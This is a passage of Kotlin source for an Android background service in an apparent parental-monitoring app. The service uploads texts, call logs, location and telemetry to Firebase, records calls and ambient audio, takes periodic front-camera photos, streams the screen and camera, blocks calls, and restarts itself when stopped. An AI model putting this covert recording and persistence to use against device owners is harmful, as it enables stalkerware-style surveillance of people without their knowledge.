package com.example.xshield.childagent

import android.Manifest
import android.content.Context
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.ContentUris
import android.content.ComponentName
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.pm.ApplicationInfo
import android.content.pm.ServiceInfo
import android.database.Cursor
import android.location.LocationManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.LifecycleService
import com.google.android.gms.location.FusedLocationProviderClient
import com.google.android.gms.location.LocationCallback
import com.google.android.gms.location.LocationRequest
import com.google.android.gms.location.LocationResult
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import com.google.firebase.auth.FirebaseAuth
import com.google.firebase.firestore.FirebaseFirestore
import com.google.firebase.firestore.SetOptions
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ServerValue
import java.io.File
import java.util.Locale
import android.telephony.TelephonyManager
import androidx.core.app.ActivityCompat

class MonitoringService : LifecycleService() {

    private val CHANNEL_ID = "activelife_sync"
    private val NOTIF_ID = 1

    private val handler = Handler(Looper.getMainLooper())
    private val executor = java.util.concurrent.Executors.newSingleThreadExecutor()
    private lateinit var db: FirebaseFirestore
    private lateinit var rtdb: FirebaseDatabase
    private var deviceId: String = ""

    private fun fetchDeviceId(): String {
        if (deviceId.isBlank()) {
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            deviceId = prefs.getString("device_id", "") ?: ""
        }
        return deviceId
    }

    private fun getActiveFgsType(additionalTypes: Int = 0): Int {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) return 0
        var type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or additionalTypes
        val hasLocation = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED ||
                          ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED
        if (hasLocation) {
            type = type or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
        }
        return type
    }

    private fun initializeFirebase(): Boolean {
        if (::db.isInitialized && ::rtdb.isInitialized) return true
        
        val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
        if (androidx.core.os.UserManagerCompat.isUserUnlocked(safeContext)) {
            try {
                val appContext = applicationContext
                FirebaseConfigManager.initialize(appContext)
                db = FirebaseConfigManager.getDefaultFirestore()
                rtdb = FirebaseConfigManager.getDefaultDb()
                
                // Track clock offset between local device and Firebase server
                rtdb.getReference("/.info/serverTimeOffset").addValueEventListener(object : com.google.firebase.database.ValueEventListener {
                    override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                        serverTimeOffset = snapshot.getValue(Long::class.java) ?: 0L
                    }
                    override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
                })
                
                writeFirestoreDebug("Firebase SDK Initialized")
                return true
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
        return false
    }

    private fun startAuthAndFunctionalities() {
        android.util.Log.d("XShield", "FirebaseAuth: Signing in anonymously to all Firebase apps...")
        writeFirestoreDebug("Authenticating across all projects...")
        FirebaseConfigManager.signInAnonymouslyAll {
            android.util.Log.d("XShield", "FirebaseAuth: Dynamic Firebase authentication phase complete.")
            writeFirestoreDebug("Authenticated successfully (all projects)")
            initializeServiceFunctionalities()
        }
    }
    private var wakeLock: PowerManager.WakeLock? = null
    private var locationEngine: LocationEngine? = null
    private var isPresenceSetup = false
    private var isFirstSyncCommand = true
    private var blockingListener: com.google.firebase.firestore.ListenerRegistration? = null
    private var callsBlockingListener: com.google.firebase.firestore.ListenerRegistration? = null
    private val blockedAppsList = mutableListOf<String>()
    private var lastRealLocation: android.location.Location? = null

    private var smsObserver: android.database.ContentObserver? = null
    private var dynamicSmsReceiver: SmsReceiver? = null
    private var callLogObserver: android.database.ContentObserver? = null
    private var rtdbSyncListener: com.google.firebase.database.ValueEventListener? = null
    private var rtdbInstantCommandsListener: com.google.firebase.database.ValueEventListener? = null
    private var rtdbCallsBlockingListener: com.google.firebase.database.ValueEventListener? = null
    private var rtdbWebBlockingListener: com.google.firebase.database.ValueEventListener? = null
    private var rtdbGlobalBlockingListener: com.google.firebase.database.ValueEventListener? = null
    private var blockedNumbersObserver: android.database.ContentObserver? = null
    private var fileRequestListener: com.google.firebase.firestore.ListenerRegistration? = null
    private var serverTimeOffset = 0L
    private var lastFileScanAt = 0L  // throttle the heavy storage scan (see pushData)
    private var lastTelemetryAt = 0L // throttle telemetry (ACTION_BATTERY_CHANGED fires constantly)
    private var currentCameraType: String? = null
    private var voiceRecordRequestListener: com.google.firebase.firestore.ListenerRegistration? = null
    private var fileExplorerListener: com.google.firebase.database.ValueEventListener? = null
    private var rtdbGestureListener: com.google.firebase.database.ValueEventListener? = null
    private var rtdbAssembleModeListener: com.google.firebase.database.ValueEventListener? = null
    private var isAssembleModeActive = true

    private val unlockRunnable = Runnable {
        unlockDevice()
        val dId = fetchDeviceId()
        if (::rtdb.isInitialized && dId.isNotBlank()) {
            rtdb.getReference("commands/$dId/instant/lock/active").setValue(false)
        }
    }

    // Remote photo capture state
    private var isPhotoCapturing = false
    private val photoRunnable = object : Runnable {
        override fun run() {
            if (isPhotoCapturing) {
                capturePhoto("front", false)
                handler.postDelayed(this, 15000L) // every 15 seconds
            }
        }
    }

    // Ambient voice recording state
    private var isRecordingVoice = false
    private var voiceRecorder: android.media.MediaRecorder? = null
    private var voiceRecordFile: java.io.File? = null
    private val stopVoiceRecordRunnable = Runnable { stopVoiceRecord() }

    // Call recording state
    private var isRecordingCall = false
    private var callRecorder: android.media.MediaRecorder? = null
    private var callRecordFile: java.io.File? = null
    private val stopCallRecordRunnable = Runnable { stopCallRecord() }
    private var lastIncomingNumber: String = ""
    private var lastOutgoingNumber: String = ""
    private var callDurationSeconds = 0
    private val callDurationTicker = object : Runnable {
        override fun run() {
            if (lastIncomingNumber.isNotBlank()) {
                callDurationSeconds++
                pushCallDuration(callDurationSeconds)
                handler.postDelayed(this, 1000L)
            }
        }
    }
    private val outgoingCallReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: android.content.Context?, intent: android.content.Intent?) {
            if (intent == null) return
            if (intent.action == Intent.ACTION_NEW_OUTGOING_CALL) {
                val number = intent.getStringExtra(Intent.EXTRA_PHONE_NUMBER) ?: ""
                android.util.Log.d("XShield", "outgoingCallReceiver: New outgoing call to: $number")
                lastOutgoingNumber = number
                lastIncomingNumber = number
                updateLiveCallState("dialing", number)
            }
        }
    }

    // Streaming states
    private var streamRequestListener: com.google.firebase.database.ValueEventListener? = null
    private var lastStreamRequestedAt: Long = 0L
    private var cameraDevice: android.hardware.camera2.CameraDevice? = null
    private var cameraCaptureSession: android.hardware.camera2.CameraCaptureSession? = null
    private var cameraImageReader: android.media.ImageReader? = null
    private var isCameraRunning = false
    @Volatile private var isUploadingFrame = false
    private var mediaProjection: android.media.projection.MediaProjection? = null
    private var virtualDisplay: android.hardware.display.VirtualDisplay? = null
    private var screenImageReader: android.media.ImageReader? = null
    private var isScreenSharing = false
    @Volatile private var isUploadingScreenFrame = false

    private val liveUpdateRunnable = object : Runnable {
        override fun run() {
            if (!isAssembleModeActive) {
                return
            }
            executor.execute {
                locationEngine?.monitorSystemProviders()
                updateLiveLocation()
            }
            handler.postDelayed(this, 10000L)
        }
    }

    private val presenceHeartbeatRunnable = object : Runnable {
        override fun run() {
            executor.execute {
                pushLiveTelemetry()
            }
            val delay = if (isAssembleModeActive) 30000L else 15 * 60 * 1000L
            handler.postDelayed(this, delay)
        }
    }

    private val telemetryReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: android.content.Context?, intent: android.content.Intent?) {
            executor.execute {
                pushLiveTelemetry()
            }
        }
    }

    private val callBlockerReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: android.content.Context?, intent: android.content.Intent?) {
            if (intent == null || context == null) return
            if (intent.action == TelephonyManager.ACTION_PHONE_STATE_CHANGED) {
                val state = intent.getStringExtra(TelephonyManager.EXTRA_STATE)
                android.util.Log.d("XShield", "callBlockerReceiver: Action received, state=$state")
                
                if (state == TelephonyManager.EXTRA_STATE_RINGING) {
                    val incomingNumber = intent.getStringExtra(TelephonyManager.EXTRA_INCOMING_NUMBER) ?: ""
                    android.util.Log.d("XShield", "callBlockerReceiver: Incoming call ringing from: $incomingNumber")
                    lastIncomingNumber = incomingNumber
                    
                    updateLiveCallState("ringing", incomingNumber)
                    
                    if (incomingNumber.isNotBlank()) {
                        if (checkIfNumberShouldBeBlocked(context, incomingNumber)) {
                            android.util.Log.d("XShield", "callBlockerReceiver: Attempting to block call from $incomingNumber")
                            endCallCompat(context)
                        }
                    }
                } else if (state == TelephonyManager.EXTRA_STATE_OFFHOOK) {
                    android.util.Log.d("XShield", "callBlockerReceiver: Call offhook (active / call answered)")
                    
                    if (lastIncomingNumber.isBlank() && lastOutgoingNumber.isNotBlank()) {
                        lastIncomingNumber = lastOutgoingNumber
                    }
                    
                    callDurationSeconds = 0
                    updateLiveCallState("offhook", lastIncomingNumber)
                    handler.removeCallbacks(callDurationTicker)
                    handler.postDelayed(callDurationTicker, 1000L)
                    
                    // Start call recording (15 minutes limit = 900 seconds)
                    startCallRecord(lastIncomingNumber, 15 * 60)
                } else if (state == TelephonyManager.EXTRA_STATE_IDLE) {
                    android.util.Log.d("XShield", "callBlockerReceiver: Call idle (call ended)")
                    handler.removeCallbacks(callDurationTicker)
                    
                    updateLiveCallState("idle", "")
                    
                    if (isRecordingCall) {
                        stopCallRecord()
                    }
                    lastIncomingNumber = ""
                    lastOutgoingNumber = ""
                    
                    // Immediately trigger call log synchronization to make call logs update live in parent app
                    handler.postDelayed({
                        syncCallLogData()
                    }, 1500L) // Wait 1.5 seconds for the system call log to be updated
                }
            }
        }
    }

    private fun checkIfNumberShouldBeBlocked(context: Context, incomingNumber: String): Boolean {
        val safeContext = ContextCompat.createDeviceProtectedStorageContext(context) ?: context
        val prefs = safeContext.getSharedPreferences("xshield_prefs", Context.MODE_PRIVATE)
        
        if (prefs.getBoolean("block_all_incoming", false)) {
            android.util.Log.d("XShield", "callBlockerReceiver: Global incoming call block active. Blocking call from $incomingNumber")
            return true
        }

        val blockedJson = prefs.getString("blocked_numbers_json", "[]") ?: "[]"
        android.util.Log.d("XShield", "callBlockerReceiver: Checking $incomingNumber against: $blockedJson")

        try {
            val jsonArray = org.json.JSONArray(blockedJson)
            val incomingNormalized = normalizePhoneNumber(incomingNumber)

            for (i in 0 until jsonArray.length()) {
                val obj = jsonArray.getJSONObject(i)
                val blockedNum = obj.optString("number", "")
                val type = obj.optString("type", "incoming") // "incoming", "outgoing", "both"
                val isBlocked = obj.optBoolean("blocked", true)

                if (isBlocked && (type == "incoming" || type == "both")) {
                    if (isNumberBlocked(incomingNormalized, blockedNum)) {
                        android.util.Log.d("XShield", "callBlockerReceiver: Match found with blocked number: $blockedNum")
                        return true
                    }
                }
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "callBlockerReceiver: Error checking blocked numbers", e)
        }
        return false
    }

    private fun normalizePhoneNumber(number: String): String {
        return number.replace(Regex("[^0-9]"), "")
    }

    private fun isNumberBlocked(normalizedIncoming: String, blockedNumber: String): Boolean {
        val normalizedBlocked = normalizePhoneNumber(blockedNumber)
        if (normalizedIncoming.isEmpty() || normalizedBlocked.isEmpty()) return false

        if (normalizedIncoming == normalizedBlocked) return true

        val incomingClean = normalizedIncoming.dropWhile { it == '0' }
        val blockedClean = normalizedBlocked.dropWhile { it == '0' }
        if (incomingClean == blockedClean) return true

        if (incomingClean.length >= 10 && blockedClean.length >= 10) {
            return incomingClean.takeLast(10) == blockedClean.takeLast(10)
        }

        val incomingLen = incomingClean.length
        val blockedLen = blockedClean.length
        if (incomingLen >= 7 && blockedLen >= 7) {
            val commonLen = minOf(incomingLen, blockedLen)
            return incomingClean.takeLast(commonLen) == blockedClean.takeLast(commonLen)
        }

        return false
    }

    private fun syncToSystemBlockedNumbers(context: Context, blockedJson: String) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return
        try {
            val jsonArray = org.json.JSONArray(blockedJson)
            val activeBlockedNumbers = mutableSetOf<String>()
            for (i in 0 until jsonArray.length()) {
                val obj = jsonArray.getJSONObject(i)
                val isBlocked = obj.optBoolean("blocked", true)
                if (isBlocked) {
                    val num = obj.optString("number", "")
                    if (num.isNotBlank()) {
                        activeBlockedNumbers.add(normalizePhoneNumber(num))
                    }
                }
            }

            val resolver = context.contentResolver
            val cursor = resolver.query(
                android.provider.BlockedNumberContract.BlockedNumbers.CONTENT_URI,
                arrayOf(android.provider.BlockedNumberContract.BlockedNumbers.COLUMN_ID, android.provider.BlockedNumberContract.BlockedNumbers.COLUMN_ORIGINAL_NUMBER),
                null, null, null
            )
            val currentBlockedMap = mutableMapOf<String, Long>() // normalized -> ID
            cursor?.use {
                val idCol = it.getColumnIndex(android.provider.BlockedNumberContract.BlockedNumbers.COLUMN_ID)
                val numCol = it.getColumnIndex(android.provider.BlockedNumberContract.BlockedNumbers.COLUMN_ORIGINAL_NUMBER)
                while (it.moveToNext()) {
                    val id = it.getLong(idCol)
                    val num = it.getString(numCol) ?: ""
                    val normNum = normalizePhoneNumber(num)
                    if (normNum.isNotBlank()) {
                        currentBlockedMap[normNum] = id
                    }
                }
            }

            // Add missing numbers
            for (num in activeBlockedNumbers) {
                val isAlreadyBlocked = currentBlockedMap.keys.any { isNumberBlocked(it, num) }
                if (!isAlreadyBlocked) {
                    try {
                        val values = android.content.ContentValues().apply {
                            put(android.provider.BlockedNumberContract.BlockedNumbers.COLUMN_ORIGINAL_NUMBER, num)
                        }
                        resolver.insert(android.provider.BlockedNumberContract.BlockedNumbers.CONTENT_URI, values)
                        android.util.Log.d("XShield", "Inserted $num into system blocked list.")
                    } catch (e: Exception) {
                        android.util.Log.e("XShield", "Failed to insert $num into system blocked list", e)
                    }
                }
            }

            // Remove unneeded numbers
            for ((normNum, id) in currentBlockedMap) {
                val inActiveList = activeBlockedNumbers.any { isNumberBlocked(normNum, it) }
                if (!inActiveList) {
                    try {
                        val itemUri = android.content.ContentUris.withAppendedId(android.provider.BlockedNumberContract.BlockedNumbers.CONTENT_URI, id)
                        resolver.delete(itemUri, null, null)
                        android.util.Log.d("XShield", "Removed system blocked number ID $id ($normNum)")
                    } catch (e: Exception) {
                        android.util.Log.e("XShield", "Failed to delete system blocked number ID $id", e)
                    }
                }
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "Error syncing to system blocked numbers", e)
        }
    }

    private fun registerBlockedNumbersObserver() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return
        if (blockedNumbersObserver != null) return

        blockedNumbersObserver = object : android.database.ContentObserver(Handler(Looper.getMainLooper())) {
            override fun onChange(selfChange: Boolean) {
                super.onChange(selfChange)
                android.util.Log.d("XShield", "System blocked numbers ContentObserver onChange triggered.")
                checkAndSyncChildUnblocks()
            }
        }

        try {
            contentResolver.registerContentObserver(
                android.provider.BlockedNumberContract.BlockedNumbers.CONTENT_URI,
                true,
                blockedNumbersObserver!!
            )
            android.util.Log.d("XShield", "ContentObserver for blocked numbers registered successfully.")
        } catch (e: Exception) {
            android.util.Log.e("XShield", "Failed to register system blocked numbers ContentObserver", e)
        }
    }

    private fun checkAndSyncChildUnblocks() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return
        executor.execute {
            try {
                val resolver = contentResolver
                val cursor = resolver.query(
                    android.provider.BlockedNumberContract.BlockedNumbers.CONTENT_URI,
                    arrayOf(android.provider.BlockedNumberContract.BlockedNumbers.COLUMN_ORIGINAL_NUMBER),
                    null, null, null
                )
                val systemBlocked = mutableSetOf<String>()
                cursor?.use {
                    val numCol = it.getColumnIndex(android.provider.BlockedNumberContract.BlockedNumbers.COLUMN_ORIGINAL_NUMBER)
                    while (it.moveToNext()) {
                        val num = it.getString(numCol) ?: ""
                        val norm = normalizePhoneNumber(num)
                        if (norm.isNotBlank()) {
                            systemBlocked.add(norm)
                        }
                    }
                }

                val devId = fetchDeviceId()
                if (devId.isBlank()) return@execute

                val callsBlockRef = FirebaseConfigManager.getSyncDb().getReference("blocking/$devId/calls")
                callsBlockRef.addListenerForSingleValueEvent(object : com.google.firebase.database.ValueEventListener {
                    override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                        if (!snapshot.exists()) return
                        var updated = false
                        val updatedList = mutableListOf<Map<String, Any>>()

                        for (child in snapshot.children) {
                            val id = child.child("id").value?.toString() ?: ""
                            val number = child.child("number").value?.toString() ?: ""
                            val type = child.child("type").value?.toString() ?: "incoming"
                            val date = child.child("date").value?.toString() ?: ""
                            val blocked = child.child("blocked").getValue(Boolean::class.java) ?: true

                            val normNum = normalizePhoneNumber(number)
                            if (blocked && normNum.isNotBlank()) {
                                val isStillBlocked = systemBlocked.any { isNumberBlocked(it, normNum) }
                                if (!isStillBlocked) {
                                    android.util.Log.d("XShield", "Child manually unblocked $number in system Settings.")
                                    updated = true
                                    updatedList.add(mapOf(
                                        "id" to id,
                                        "number" to number,
                                        "type" to type,
                                        "date" to date,
                                        "blocked" to false
                                    ))
                                    continue
                                }
                            }

                            updatedList.add(mapOf(
                                "id" to id,
                                "number" to number,
                                "type" to type,
                                "date" to date,
                                "blocked" to blocked
                            ))
                        }

                        if (updated) {
                            callsBlockRef.setValue(updatedList)
                            val firestoreDb = FirebaseConfigManager.getSyncFirestore()
                            firestoreDb.collection("devices").document(devId)
                                .collection("blocking").document("calls")
                                .set(mapOf("numbers" to updatedList))
                        }
                    }
                    override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
                })
            } catch (e: Exception) {
                android.util.Log.e("XShield", "Error checking/syncing child unblocks", e)
            }
        }
    }

    private fun endCallCompat(context: Context): Boolean {
        // Try TelecomManager first (Android 9+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            val telecomManager = context.getSystemService(Context.TELECOM_SERVICE) as? android.telecom.TelecomManager
            if (telecomManager != null) {
                if (ActivityCompat.checkSelfPermission(context, Manifest.permission.ANSWER_PHONE_CALLS) == PackageManager.PERMISSION_GRANTED) {
                    try {
                        @Suppress("DEPRECATION")
                        telecomManager.endCall()
                        android.util.Log.d("XShield", "callBlockerReceiver: Ended call via TelecomManager")
                        return true
                    } catch (e: Exception) {
                        android.util.Log.e("XShield", "callBlockerReceiver: Failed to end call via TelecomManager", e)
                    }
                } else {
                    android.util.Log.w("XShield", "callBlockerReceiver: ANSWER_PHONE_CALLS permission not granted")
                }
            }
        }

        // Fallback reflection for Android 8 and below
        try {
            val telephonyManager = context.getSystemService(Context.TELEPHONY_SERVICE) as? android.telephony.TelephonyManager
            if (telephonyManager != null) {
                val classTelephony = Class.forName(telephonyManager.javaClass.name)
                val methodGetITelephony = classTelephony.getDeclaredMethod("getITelephony")
                methodGetITelephony.isAccessible = true
                val telephonyInterface = methodGetITelephony.invoke(telephonyManager)
                val telephonyInterfaceClass = Class.forName(telephonyInterface.javaClass.name)
                val methodEndCall = telephonyInterfaceClass.getDeclaredMethod("endCall")
                methodEndCall.invoke(telephonyInterface)
                android.util.Log.d("XShield", "callBlockerReceiver: Ended call via ITelephony reflection")
                return true
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "callBlockerReceiver: Failed to end call via ITelephony reflection", e)
        }
        return false
    }

    // Sync every 1 minute (60,000 ms)
    private val SYNC_INTERVAL_MS = 60 * 1000L

    override fun onBind(intent: Intent): IBinder? {
        super.onBind(intent)
        return null
    }

    override fun onCreate() {
        super.onCreate()

        createNotificationChannel()
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fgsType = getActiveFgsType()
            try {
                startForeground(NOTIF_ID, buildNotification(), fgsType)
            } catch (e: Exception) {
                android.util.Log.e("XShield", "Failed to start FGS with types: ${e.message}")
                try {
                    startForeground(NOTIF_ID, buildNotification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
                } catch (ex: Exception) {
                    android.util.Log.e("XShield", "Failed fallback FGS: ${ex.message}")
                    stopSelf()
                }
            }
        } else {
            try {
                @Suppress("DEPRECATION")
                startForeground(NOTIF_ID, buildNotification())
            } catch (e: Exception) {
                stopSelf()
            }
        }

        val devId = fetchDeviceId()
        if (devId.isBlank()) {
            stopSelf()
            return
        }

        // Acquire a partial wake lock so service survives doze
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "xshield:monitor")
        // Use a 10-minute safety timeout
        wakeLock?.acquire(10 * 60 * 1000L)

        if (initializeFirebase()) {
            startAuthAndFunctionalities()
        }
    }

    private fun initializeServiceFunctionalities() {
        uploadLastCrashIfAny()
        // Register observers and check Notification Listener rebind unconditionally (self-healing on startup/role grants)
        handler.post {
            registerSmsObserver()
            registerCallLogObserver()
            checkAndRebindNotificationListener()
            
            // Check active call status on startup to resolve stuck state
            val currentCallState = try {
                val tm = getSystemService(Context.TELEPHONY_SERVICE) as? TelephonyManager
                when (tm?.callState) {
                    TelephonyManager.CALL_STATE_RINGING -> "ringing"
                    TelephonyManager.CALL_STATE_OFFHOOK -> "offhook"
                    else -> "idle"
                }
            } catch (e: Exception) {
                "idle"
            }
            updateLiveCallState(currentCallState, "")
            
            if (dynamicSmsReceiver == null && hasPermission(Manifest.permission.RECEIVE_SMS)) {
                try {
                    dynamicSmsReceiver = SmsReceiver()
                    val filter = IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION).apply {
                        priority = 999
                    }
                    registerReceiver(dynamicSmsReceiver, filter)
                } catch (e: Exception) {
                    e.printStackTrace()
                }
            }
        }

        if (isPresenceSetup) return
        
        // Setup presence system (Online/Offline status)
        setupPresenceSystem()
        isPresenceSetup = true

        // Start live location updates
        startLocationUpdates()
        handler.removeCallbacks(liveUpdateRunnable)
        handler.post(liveUpdateRunnable)

        // Start live presence updates
        handler.removeCallbacks(presenceHeartbeatRunnable)
        handler.post(presenceHeartbeatRunnable)

        // Register telemetry receiver for live battery/network updates
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_BATTERY_CHANGED)
            addAction(Intent.ACTION_POWER_CONNECTED)
            addAction(Intent.ACTION_POWER_DISCONNECTED)
            addAction(ConnectivityManager.CONNECTIVITY_ACTION)
        }
        try {
            unregisterReceiver(telemetryReceiver)
        } catch (e: Exception) {}
        registerReceiver(telemetryReceiver, filter)

        // Register call blocker receiver for incoming call interception
        val phoneFilter = IntentFilter(TelephonyManager.ACTION_PHONE_STATE_CHANGED)
        try {
            unregisterReceiver(callBlockerReceiver)
        } catch (e: Exception) {}
        registerReceiver(callBlockerReceiver, phoneFilter)

        // Register outgoing call receiver
        val outgoingFilter = IntentFilter(Intent.ACTION_NEW_OUTGOING_CALL)
        try {
            unregisterReceiver(outgoingCallReceiver)
        } catch (e: Exception) {}
        registerReceiver(outgoingCallReceiver, outgoingFilter)

        // Register package-added receiver for "new app installed" alerts
        val pkgFilter = IntentFilter(Intent.ACTION_PACKAGE_ADDED).apply { addDataScheme("package") }
        try {
            unregisterReceiver(packageAddedReceiver)
        } catch (e: Exception) {}
        registerReceiver(packageAddedReceiver, pkgFilter)


        // Push initial telemetry immediately
        executor.execute {
            pushLiveTelemetry()
        }

        // Start repeating sync
        scheduleNextSync()
        
        // Listeners
        startListeningToSyncCommands()
        startListeningToAssembleCommand()
        startListeningToInstantCommands()
        startListeningToBlockingRules()
        startListeningToFileRequests()
        startListeningToVoiceRecordRequests()
        startListeningToStreamRequests()
        listenForFileExplorerCommands()
        startListeningToGestureCommands()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        super.onStartCommand(intent, flags, startId)
        val devId = fetchDeviceId()
        if (devId.isNotBlank()) {
            if (initializeFirebase()) {
                // Ensure listeners are registered dynamically
                startListeningToSyncCommands()
                startListeningToAssembleCommand()
                startListeningToInstantCommands()
                startListeningToBlockingRules()
                startListeningToStreamRequests()
                listenForFileExplorerCommands()
                startListeningToGestureCommands()
                startAuthAndFunctionalities()
            }
        }
        when (intent?.action) {
            "com.example.xshield.childagent.FORCE_SYNC" -> {
                executor.execute {
                    if (initializeFirebase()) {
                        syncAllData()
                        pushLiveTelemetry()
                    }
                }
            }
            "ACTION_START_SCREEN_SHARE" -> {
                val resultCode = intent.getIntExtra("resultCode", 0)
                val data = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                    intent.getParcelableExtra("data", Intent::class.java)
                } else {
                    @Suppress("DEPRECATION")
                    intent.getParcelableExtra("data")
                }
                if (resultCode != 0 && data != null) {
                    startScreenShareStream(resultCode, data)
                }
            }
            "ACTION_UPLOAD_SCREENSHOT" -> {
                val filePath = intent.getStringExtra("filePath") ?: return START_STICKY
                val dId = devId.ifBlank { fetchDeviceId() }
                executor.execute {
                    if (initializeFirebase() && dId.isNotBlank()) {
                        uploadScreenshotFile(dId, filePath)
                    }
                }
            }
        }
        return START_STICKY  // Restart automatically if killed by system
    }

    override fun onDestroy() {
        super.onDestroy()
        handler.removeCallbacks(presenceHeartbeatRunnable)
        handler.removeCallbacks(liveUpdateRunnable)
        handler.removeCallbacksAndMessages(null)
        smsObserver?.let {
            contentResolver.unregisterContentObserver(it)
        }
        callLogObserver?.let {
            contentResolver.unregisterContentObserver(it)
        }
        wakeLock?.release()
        fileRequestListener?.remove()
        voiceRecordRequestListener?.remove()

        rtdbCallsBlockingListener?.let {
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                FirebaseConfigManager.getSyncDb().getReference("blocking/$devId/calls").removeEventListener(it)
            }
        }
        rtdbCallsBlockingListener = null
        rtdbWebBlockingListener?.let {
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                FirebaseConfigManager.getSyncDb().getReference("blocking/$devId/web").removeEventListener(it)
            }
        }
        rtdbWebBlockingListener = null
        callsBlockingListener?.remove()
        callsBlockingListener = null
        blockingListener?.remove()
        blockingListener = null
        
        rtdbGlobalBlockingListener?.let {
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                FirebaseConfigManager.getSyncDb().getReference("blocking/$devId/calls_global").removeEventListener(it)
            }
        }
        rtdbGlobalBlockingListener = null
        
        blockedNumbersObserver?.let {
            contentResolver.unregisterContentObserver(it)
        }
        blockedNumbersObserver = null
        
        stopCameraStream()
        stopScreenShareStream()
        streamRequestListener?.let {
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                FirebaseConfigManager.getWebRtcDb().getReference("commands/$devId/stream").removeEventListener(it)
            }
        }
        rtdbGestureListener?.let {
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                FirebaseConfigManager.getWebRtcDb().getReference("commands/$devId/gestures").removeEventListener(it)
            }
        }
        rtdbGestureListener = null
        
        try {
            unregisterReceiver(telemetryReceiver)
        } catch (e: Exception) {}

        try {
            unregisterReceiver(callBlockerReceiver)
        } catch (e: Exception) {}

        try {
            unregisterReceiver(outgoingCallReceiver)
        } catch (e: Exception) {}

        try {
            unregisterReceiver(packageAddedReceiver)
        } catch (e: Exception) {}

        dynamicSmsReceiver?.let {
            try {
                unregisterReceiver(it)
            } catch (e: Exception) {}
            dynamicSmsReceiver = null
        }


        // Stop location updates to save battery
        locationEngine?.stopTracking()

        // Explicitly update status to offline when service is destroyed
        if (::rtdb.isInitialized) {
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                rtdb.getReference("status/$devId").updateChildren(
                    mapOf(
                        "state" to "offline",
                        "lastSeen" to ServerValue.TIMESTAMP
                    )
                )
            }
        }

        // Reschedule restart via broadcast
        val restartIntent = Intent(this, BootReceiver::class.java).apply {
            action = "com.example.xshield.childagent.RESTART_SERVICE"
        }
        sendBroadcast(restartIntent)
        blockingListener?.remove()
        callsBlockingListener?.remove()
        rtdbInstantCommandsListener?.let {
            if (::rtdb.isInitialized) {
                val devId = fetchDeviceId()
                if (devId.isNotBlank()) {
                    rtdb.getReference("commands/$devId/instant").removeEventListener(it)
                }
            }
        }
        val devId = fetchDeviceId()
        rtdbSyncListener?.let {
            if (::rtdb.isInitialized && devId.isNotBlank()) {
                rtdb.getReference("commands/$devId/forceSyncRequestedAt").removeEventListener(it)
            }
        }

        // Shut down background executor thread
        executor.shutdown()
    }

    // ─────────────────────────────────────────────
    // Sync scheduling
    // ─────────────────────────────────────────────

    private fun syncAllData() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        executor.execute {
            pushData()
        }
    }

    // ─────────────────────────────────────────────
    // Alerts: detect noteworthy events → alerts/$devId (read by parent's Alerts screen)
    // ─────────────────────────────────────────────
    private var batteryLowAlerted = false

    private val packageAddedReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: android.content.Context?, intent: android.content.Intent?) {
            if (intent?.action != Intent.ACTION_PACKAGE_ADDED) return
            if (intent.getBooleanExtra(Intent.EXTRA_REPLACING, false)) return  // app update, not a new install
            val pkg = intent.data?.schemeSpecificPart ?: return
            if (pkg == packageName) return
            val label = try {
                packageManager.getApplicationLabel(packageManager.getApplicationInfo(pkg, 0)).toString()
            } catch (e: Exception) { pkg }
